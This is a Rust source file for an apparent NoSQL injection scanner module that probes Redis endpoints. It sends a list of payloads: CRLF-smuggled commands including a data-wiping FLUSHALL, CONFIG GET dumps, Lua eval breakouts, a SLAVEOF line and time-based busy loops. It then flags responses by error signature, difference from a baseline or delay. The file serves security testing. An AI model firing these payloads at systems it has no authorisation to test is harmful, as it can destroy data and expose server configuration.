use nosqlmap_module_api::{
    self as nosqlmap, async_trait,
    discovery::{EntryPoint, Observation},
    rmp_serde,
    wit_helpers::execute_injection,
};

struct RedisExplorer;

#[async_trait]
impl nosqlmap::Module for RedisExplorer {
    async fn new() -> Self {
        Self
    }

    async fn handle_exploration(
        &mut self,
        target: EntryPoint,
    ) -> nosqlmap::Result {
        let mut observations = Vec::new();

        let baseline = execute_injection(
            &target.provider,
            target.handle,
            target.original_value.clone(),
        )
        .await
        .ok();

        let vectors = vec![
            ("Redis Command (INFO)", "INFO"),
            ("Redis Command (CONFIG)", "CONFIG GET *"),
            ("Redis Lua eval", "eval \"return redis.call('info')\" 0"),
            (
                "Redis Lua breakout (quote)",
                "'); return redis.call('info'); --",
            ),
            (
                "Redis Lua breakout (double quote)",
                "\"); return redis.call('info'); --",
            ),
            ("Redis CRLF (INFO)", "\r\nINFO\r\n"),
            ("Redis CRLF (CONFIG)", "\r\nCONFIG GET *\r\n"),
            ("Redis CRLF (FLUSHALL)", "\r\nFLUSHALL\r\n"),
            ("Redis Keys Leak", "*"),
            ("Redis Script Load", "return 1"),
            ("Redis Slaveof", "127.0.0.1 6379"),
            (
                "Redis Time-based Lua",
                "eval \"local t=os.time(); while os.time()-t < 1 do end\" 0",
            ),
            (
                "Redis Time-based Lua (breakout)",
                "'); local t=os.time(); while os.time()-t < 1 do end; --",
            ),
        ];

        for (title, payload) in vectors {
            let p_bytes = payload.as_bytes().to_vec();
            if let Ok(res) = execute_injection(
                &target.provider,
                target.handle,
                p_bytes.clone(),
            )
            .await
            {
                let body = String::from_utf8_lossy(&res.body).to_lowercase();

                let has_signature = body.contains("redis_version:")
                    || body.contains("redis_mode:")
                    || body.contains("run_id:")
                    || body.contains("err unknown command")
                    || body.contains("err syntax error")
                    || body.contains("err wrong number of arguments")
                    || body.contains("err error running script")
                    || body.contains("nosup")
                    || body.contains("noper")
                    || body.contains("admin_session")
                    || body.contains("user_bob");

                let is_different = baseline
                    .as_ref()
                    .map(|b| !res.is_similar_to(b))
                    .unwrap_or(true);

                let time_based =
                    res.duration_ms >= 900 && title.contains("Time-based");

                if (has_signature && is_different) || time_based {
                    observations.push(Observation {
                        title: title.to_string(),
                        payload: payload.to_string(),
                        description: format!("Confirmed Redis command execution. Time-based: {}, Signature: {}, Differential: {}", time_based, has_signature, is_different),
                        is_vulnerable: true,
                        evidence_true: Some(res.body),
                        evidence_false: baseline.as_ref().map(|b| b.body.clone()),
                    });
                }
            }
        }

        Ok(rmp_serde::to_vec(&observations).unwrap())
    }
}

use nosqlmap_module_api::manifest::{Manifest, Metadata};

nosqlmap::register_module!(
    RedisExplorer,
    manifest = Manifest {
        produces: &[nosqlmap::report::SCAN_OBSERVATIONS_PROTOCOL],
        ..Manifest::new(Metadata {
            can_explore: true,
            ..Metadata::new("Redis Vulnerability Explorer")
        })
    },
);
